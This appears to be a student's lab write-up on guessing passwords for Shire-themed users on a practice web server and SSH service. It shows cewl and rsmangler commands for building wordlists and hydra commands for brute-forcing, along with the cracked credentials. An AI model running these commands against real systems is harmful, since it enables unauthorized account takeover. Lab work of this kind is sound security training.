# Lab Overview
In this lab, the objective is to guess passwords to a variety of user accounts for an HTTP server and for linux. In the lab, the user's that I will be trying to break into are members of the shire. Bilbo, Frodo, Pippin and Samwise. 

## Step 1: Discovery and Preparation Phase
The first part of the lab is to gather information about the domain that the user's are apart of (the web server). The main function of the site is to provider Bios for each member of the Shire.
 
Main page of the site:
![image](https://user-images.githubusercontent.com/43732437/154869498-cdd3dc0e-7e52-4aa5-b89b-e661625ab896.png)

The main page of the site is not password protected. However, when trying to access the **/secret/**, directory, we are blocked by a login form. 

![image](https://user-images.githubusercontent.com/43732437/154869614-5b3e264f-0502-4cf4-9e5f-ee10baa1702e.png)

In order to guess the passwords of all the possible users of the site, I will be creating custom wordlists based on each of the users biographies. To accomplish this, I'll be using **cewl**. 

Command to generate raw wordlist for each user individually: 

`cewl http://10.0.5.21/bios/bilbo -m 5 -w ~/Desktop/bilbo.txt`

The command above will generate a wordlist based on the biography page from each user. The `-m 5` option specifies that cewl should only be looking for words that are 5 or more characters within this page. 

Once a raw wordlist has been created for each user's bios, we need to transform the wordlists into words that would more likely be used as passwords. For example, adding numbers and special characters. For this, we'll be using a tool called **rsmangler**.

![image](https://user-images.githubusercontent.com/43732437/154870277-ebda336b-7bfc-453d-be94-4b03e80a8c4b.png)

The image above is a snip of the man page for rsmangler. The command I'll be using to generate the new password lists for each user is:
`rsmangler --file samwise.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise.mangled.txt`

This command will automatically generate the new "mangled" wordlist and will contain many more entries. 

Now that I have the final form of the wordlists, it's time for action.

## Step 2: Action
To actually guess the passwords, I'll be using the **hydra** tool. 
Man page for Hydra:
![image](https://user-images.githubusercontent.com/43732437/154870692-9dc676b3-5fa9-492b-85e6-752bac473a7b.png)


The command I'll be using the start the guessing process will be:

`hydra -l frodo -P ~/Desktop/frodo.mangled.txt -s 80 -f 10.0.5.21 http-get /secret/`

The `-l` switch specifies the username that hydra should use to check with the passwords. `-s` specifies the port of the service I will be attacking. `/service/` is the directory that is password protected, and the directory we should be trying the passwords against. 

Since we are attempting to break in to an unsecured HTTP server with no request limit, the process of guessing the passwords was completed very quickly. 

**Results:**

[80][http-get] host: 10.0.5.21   login: bilbo   password: Rivendell107

[80][http-get] host: 10.0.5.21   login: frodo   password: 1Brandywine

[80][http-get] host: 10.0.5.21   login: pippin   password: adminPippin

[80][http-get] host: 10.0.5.21   login: samwise   password: RosieRosie


### Brute Forcing System (Linux) Accounts
The process for guessing a linux system password is similar to the process of guessing HTTP server passwords. The difference here is we will be testing the passwords via the ssh protocol, which usually has a request limit of 3 failed logins before the connection is terminated. Fortunately for me, in this instance the ssh protocol did not tear down and seemed to have an unlimited number of failed logins allowed because I never ran into a problem where the connection was lost. The command for this process is slightly different:

`hydra -l frodo -p ~/Desktop/frodo.mangled.txt 10.0.5.21 -t 64 ssh`

Much of the command is the same structure as HTTP, except we are specifying the amount of threads we want hydra to use to speed of the process. 

**Results:**

[22][ssh] host: 10.0.5.21   login: bilbo.baggins   password: Frodo2013

[22][ssh] host: 10.0.5.21   login: frodo.baggins   password: Strider2020

[22][ssh] host: 10.0.5.21   login: peregrin.took   password: Peregrin123

[22][ssh] host: 10.0.5.21   login: samwise.gamgee  password: Mallorn79

This process took 5-10 minutes per user, compared to around 60sec per user for HTTP.





